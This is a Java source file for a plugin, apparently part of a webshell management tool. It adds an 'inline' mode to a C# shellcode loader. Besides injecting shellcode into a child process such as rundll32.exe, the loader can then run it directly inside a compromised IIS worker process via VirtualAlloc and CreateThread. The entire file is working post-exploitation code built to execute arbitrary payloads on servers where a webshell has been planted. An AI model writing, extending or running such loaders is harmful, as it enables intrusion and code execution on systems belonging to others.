package shells.plugins.csharp;

import core.annotation.PluginAnnotation;
import core.shell.ShellEntity;
import core.ui.component.dialog.GOptionPane;
import java.awt.BorderLayout;
import java.awt.Component;
import java.awt.FlowLayout;
import java.awt.event.ActionEvent;
import java.awt.event.ActionListener;
import java.io.InputStream;
import java.lang.reflect.Method;
import javax.swing.JComboBox;
import javax.swing.JLabel;
import javax.swing.JPanel;
import util.Log;
import util.functions;

/**
 * C# 内存加载插件（原 shells.plugins.csharp.ShellcodeLoader 只负责把 assets/AsmLoader.dll include 进 payload）。
 *
 * 在 ShellcodeLoader 面板顶部增加“加载方式”下拉框：
 *   - 注入进程 (子进程注入)        原有行为：把 shellcode 注入 excuteFile 指定的进程（默认 rundll32.exe）
 *   - Inline 本地执行 (当前进程)   不另起子进程，AsmLoader 在 payload 所在进程内直接
 *                                 VirtualAlloc + Marshal.Copy + CreateThread
 *                                 （对应 DLL 中 excuteFile 为空的分支，UI 侧发送 type=local）
 *
 * 注意：Inline 模式的 shellcode 与 C# payload 宿主进程同生命周期，ExitProcess 类载荷会结束当前
 * 工作进程（IIS 应用池一般会自动重启，但正在处理的请求会中断）。
 */
@PluginAnnotation(
        payloadName = "CSharpDynamicPayload",
        Name = "ShellcodeLoader",
        DisplayName = "内存加载"
)
public class ShellcodeLoader extends shells.plugins.generic.ShellcodeLoader {
    private static final String CLASS_NAME = "AsmLoader.Run";

    private static final String MODE_INJECT = "注入进程 (子进程注入)";
    private static final String MODE_INLINE = "Inline 本地执行 (当前进程)";

    private JComboBox modeComboBox;

    @Override
    public boolean load() {
        if (!this.loadState) {
            try {
                InputStream inputStream = this.getClass().getResourceAsStream("assets/AsmLoader.dll");
                byte[] data = functions.readInputStream(inputStream);
                inputStream.close();
                if (this.payload.include(CLASS_NAME, data)) {
                    this.loadState = true;
                    GOptionPane.showMessageDialog((Component) this.corePanel, (Object) "Load success", (String) "提示", (int) 1);
                } else {
                    GOptionPane.showMessageDialog((Component) this.corePanel, (Object) "Load fail", (String) "提示", (int) 2);
                }
            } catch (Exception e) {
                Log.error(e);
                GOptionPane.showMessageDialog((Component) this.corePanel, (Object) e.getMessage(), (String) "提示", (int) 2);
            }
        }
        return this.loadState;
    }

    @Override
    public String getClassName() {
        return CLASS_NAME;
    }

    @Override
    public void init(ShellEntity shellEntity) {
        super.init(shellEntity);

        this.modeComboBox = new JComboBox(new Object[]{MODE_INJECT, MODE_INLINE});
        this.modeComboBox.setToolTipText("Inline 模式不注入子进程，shellcode 在 C# payload 进程内直接执行；ExitProcess 类载荷会结束当前工作进程");

        // 重新排布 ShellcodeLoader 页：顶栏（注入目标/加载方式/Load/Run）+ 下方 shellcode 输入区
        this.shellcodeLoaderPanel.removeAll();
        this.shellcodeLoaderPanel.setLayout(new BorderLayout());
        JPanel bar = new JPanel(new FlowLayout(FlowLayout.LEFT, 4, 2));
        bar.add(this.excuteFileLabel);
        bar.add(this.excuteFileTextField);
        bar.add(this.archLabel);
        bar.add(new JLabel("加载方式:"));
        bar.add(this.modeComboBox);
        bar.add(this.loadButton);
        bar.add(this.runButton);
        this.shellcodeLoaderPanel.add(bar, BorderLayout.NORTH);
        this.shellcodeLoaderPanel.add(this.shellcodeTextScrollPane, BorderLayout.CENTER);

        // 父类 init 已把 Load/Run 绑到私有 loadButtonClick/runButtonClick，这里改成自己的分发
        ActionListener[] loadListeners = this.loadButton.getActionListeners();
        for (int i = 0; i < loadListeners.length; i++) {
            this.loadButton.removeActionListener(loadListeners[i]);
        }
        ActionListener[] runListeners = this.runButton.getActionListeners();
        for (int i = 0; i < runListeners.length; i++) {
            this.runButton.removeActionListener(runListeners[i]);
        }
        this.loadButton.addActionListener(new ActionListener() {
            public void actionPerformed(ActionEvent e) {
                invokeSuper("loadButtonClick");
            }
        });
        this.runButton.addActionListener(new ActionListener() {
            public void actionPerformed(ActionEvent e) {
                onRun();
            }
        });
        this.modeComboBox.addActionListener(new ActionListener() {
            public void actionPerformed(ActionEvent e) {
                updateMode();
            }
        });
        updateMode();
    }

    private boolean isInlineMode() {
        return this.modeComboBox != null && MODE_INLINE.equals(this.modeComboBox.getSelectedItem());
    }

    private void updateMode() {
        boolean inline = isInlineMode();
        this.excuteFileLabel.setEnabled(!inline);
        this.excuteFileTextField.setEnabled(!inline);
        this.archLabel.setEnabled(!inline);
        this.loadButton.setEnabled(true);
        this.runButton.setEnabled(true);
    }

    private void onRun() {
        if (!isInlineMode()) {
            invokeSuper("runButtonClick");
            return;
        }
        if (!load()) {
            return;
        }
        String shellcodeHex = this.shellcodeTextArea.getText().trim();
        if (shellcodeHex.length() == 0) {
            GOptionPane.showMessageDialog((Component) this.corePanel, (Object) "shellcodeHex 为空", (String) "提示", (int) 2);
            return;
        }
        try {
            // excuteFile 传空串：父类 runShellcode 会发送 type=local，AsmLoader 走进程内 VirtualAlloc + CreateThread
            byte[] result = this.runShellcode("", functions.hexToByte(shellcodeHex), 0);
            String out = this.encoding.Decoding(result);
            Log.log(out);
            GOptionPane.showMessageDialog((Component) this.corePanel, (Object) out, (String) "提示", (int) 1);
        } catch (Throwable e) {
            Log.error(e);
            GOptionPane.showMessageDialog((Component) this.corePanel, (Object) String.valueOf(e), (String) "提示", (int) 2);
        }
    }

    /** 复用父类的私有 loadButtonClick / runButtonClick（注入分支行为不变） */
    private void invokeSuper(String methodName) {
        try {
            Method m = shells.plugins.generic.ShellcodeLoader.class.getDeclaredMethod(methodName, ActionEvent.class);
            m.setAccessible(true);
            m.invoke(this, new ActionEvent(this.corePanel, ActionEvent.ACTION_PERFORMED, methodName));
        } catch (Throwable e) {
            Log.error(e);
            GOptionPane.showMessageDialog((Component) this.corePanel, (Object) String.valueOf(e), (String) "提示", (int) 2);
        }
    }
}
